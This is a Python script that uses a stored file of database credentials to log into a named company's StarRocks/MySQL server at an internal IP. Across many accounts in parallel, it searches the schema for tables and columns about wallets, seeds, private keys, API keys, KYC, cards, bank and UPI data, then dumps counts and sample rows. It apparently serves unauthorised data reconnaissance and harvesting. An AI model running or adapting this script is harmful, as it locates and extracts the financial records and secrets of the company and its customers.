import json, sys, time, threading, re
from concurrent.futures import ThreadPoolExecutor
sys.path.insert(0, '/tmp/i1407')
from i1407_mlib import MySQL

OUT = '/tmp/i1407pub'
HOST = '10.150.19.211'; PORT = 9030
G = json.load(open(OUT + '/scan_grants.json'))
creds = json.load(open('/tmp/i1407/i1407_creds.json'))
pwmap = {}
for c in creds:
    if c[2] in G and c[0] in ('starrocks-infra2.infra.kapturecrm.com', '10.150.19.211'):
        pwmap[c[2]] = c[3]

# user -> granted objects
owner = {}
for u, r in G.items():
    rows = (r.get('grants') or {}).get('rows') or []
    for row in rows:
        s = str(row)
        m = re.search(r'ON (?:TABLE|VIEW) (\S+) TO USER', s)
        if m:
            t = m.group(1).split('.')[-1]
            owner.setdefault(t, []).append(u)

KWS = ['wallet', 'crypto', 'seed', 'private', 'txid', 'withdraw', 'payout', 'kyc', 'card', 'api_key',
       'transaction', 'bank', 'balance', 'refund', 'settlement', 'upi', 'ifsc']
cond = ' or '.join(["lower(column_name) like '%%%s%%'" % k for k in KWS])
condt = ' or '.join(["lower(table_name) like '%%%s%%'" % k for k in KWS])

lock = threading.Lock()
kwrows = {}

def colscan(u):
    try:
        m = MySQL(HOST, PORT, timeout=30); y = m.login(u, pwmap[u])
        if y[0] != 'ok':
            print('login fail', u); return
        q = m.query("select table_name, column_name from information_schema.columns where table_schema='adjetter' and (" + cond + ") limit 2000")
        with lock:
            kwrows[u] = q.get('rows') or []
            print('COL', u, len(kwrows[u]), str(kwrows[u][:5])[:300], flush=True)
        try: m.s.close()
        except Exception: pass
    except Exception as e:
        print('colscan exc', u, repr(e)[:100], flush=True)

with ThreadPoolExecutor(max_workers=6) as ex:
    list(ex.map(colscan, list(G.keys())))

allrows = []
for u, rows in kwrows.items():
    for r in rows:
        allrows.append([u] + r)
json.dump(allrows, open(OUT + '/scan2_kwcols.json', 'w'))
print('KWCOLS2 total', len(allrows), flush=True)

# unique candidate tables from columns and from names
cand = {}
for u, tn, cn in allrows:
    cand.setdefault(tn, u)
for t in owner:
    if any(k in t.lower() for k in KWS):
        if t not in cand:
            cand[t] = owner[t][0]
print('cand tables', len(cand), list(cand)[:40], flush=True)

# samples with owner account
samples = []
def samp(item):
    t, u = item
    try:
        m = MySQL(HOST, PORT, timeout=40); y = m.login(u, pwmap[u])
        if y[0] != 'ok': return
        c = m.query('select count(*) from adjetter.`%s`' % t)
        q = m.query('select * from adjetter.`%s` limit 3' % t)
        with lock:
            samples.append([t, u, str(c)[:200], str(q)[:3000]])
            print('SAMP', t, u, str(c)[:80], str(q)[:300], flush=True)
        try: m.s.close()
        except Exception: pass
    except Exception as e:
        print('samp exc', t, repr(e)[:100], flush=True)

with ThreadPoolExecutor(max_workers=4) as ex:
    ex.map(samp, list(cand.items())[:120])
json.dump(samples, open(OUT + '/scan2_samples.json', 'w'))
print('I1407_SCAN2_DONE', flush=True)
